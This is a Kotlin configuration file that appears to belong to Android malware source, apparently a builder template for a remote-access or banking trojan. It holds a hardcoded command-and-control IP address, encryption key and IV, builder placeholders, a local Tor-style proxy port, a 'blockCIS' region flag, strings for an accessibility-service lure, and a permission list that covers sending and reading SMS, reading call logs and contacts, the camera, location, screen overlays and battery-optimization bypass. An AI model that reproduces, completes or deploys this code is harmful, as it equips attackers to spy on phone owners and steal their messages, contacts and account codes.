package com.xxx.zzz.globp

import android.Manifest
import com.xxx.zzz.BuildConfig

object Constantsfd {

    val debug = if (BuildConfig.DEBUG) false else "%debug1%" == "%debug%"
    val blockCIS = if (BuildConfig.DEBUG) false else "%blockCIS1%" == "%blockCIS%"
    val addWaitView = if (BuildConfig.DEBUG) false else "%addWaitView1%" == "%addWaitView%"

    //--------------Settings Connect Panal---------
    val DEVELOPMENT_SERVER: String = if (BuildConfig.DEBUG) "http://147.78.103.222:80" else "glink"
    val k: String = if (BuildConfig.DEBUG) "RahAjF0XWXw5dlRqr6ckES5wIKnGkLX0" else "%INSERT_KEY_HERE%"
    val IV: String = if (BuildConfig.DEBUG) "0123456789abcdef" else "%INSERT_INITIAL_KEY_HERE%"
    val tag: String = if (BuildConfig.DEBUG) "tag" else "%INSERT_TAG_HERE%"
    val transportMode: String = if (BuildConfig.DEBUG) "normal" else "%INSERT_TRANSPORT_MODE%"
    val proxyHost: String = if (BuildConfig.DEBUG) "127.0.0.1" else "%INSERT_PROXY_HOST%"
    val proxyPort: String = if (BuildConfig.DEBUG) "9050" else "%INSERT_PROXY_PORT%"
    val heartbeatSec: String = if (BuildConfig.DEBUG) "15" else "%INSERT_HEARTBEAT_SEC%"
    val autoSync: String = if (BuildConfig.DEBUG) "1" else "%INSERT_AUTO_SYNC%"

    //------------Constants replace java class------
    val access1: String = if (BuildConfig.DEBUG) "Start Accessibility" else "%INSERT_ACCESS1_HERE%"
    val access2: String =
        if (BuildConfig.DEBUG) "Accessibility Service" else "%INSERT_ACCESS2_HERE%"
    val acname: String = "%Enable_Accessibility_Service%"

    val PERMISSIONS = arrayOf(
        Manifest.permission.WRITE_EXTERNAL_STORAGE,
        Manifest.permission.READ_EXTERNAL_STORAGE,
        Manifest.permission.READ_SMS,
        Manifest.permission.SEND_SMS,
        Manifest.permission.RECEIVE_SMS,
        Manifest.permission.READ_PHONE_STATE,
        Manifest.permission.READ_PHONE_NUMBERS,
        Manifest.permission.READ_CALL_LOG,
        Manifest.permission.CALL_PHONE,
        Manifest.permission.ACCESS_COARSE_LOCATION,
        Manifest.permission.READ_CONTACTS,
        Manifest.permission.WRITE_CONTACTS,
        Manifest.permission.GET_ACCOUNTS,
        Manifest.permission.CAMERA
    )

    val PERMISSIONS2 = arrayOf(
        Manifest.permission.REQUEST_IGNORE_BATTERY_OPTIMIZATIONS
    )

    val PERMISSIONS3 = arrayOf(
        Manifest.permission.SYSTEM_ALERT_WINDOW
    )

    val PERMISSIONSA = PERMISSIONS + PERMISSIONS2 + PERMISSIONS3
}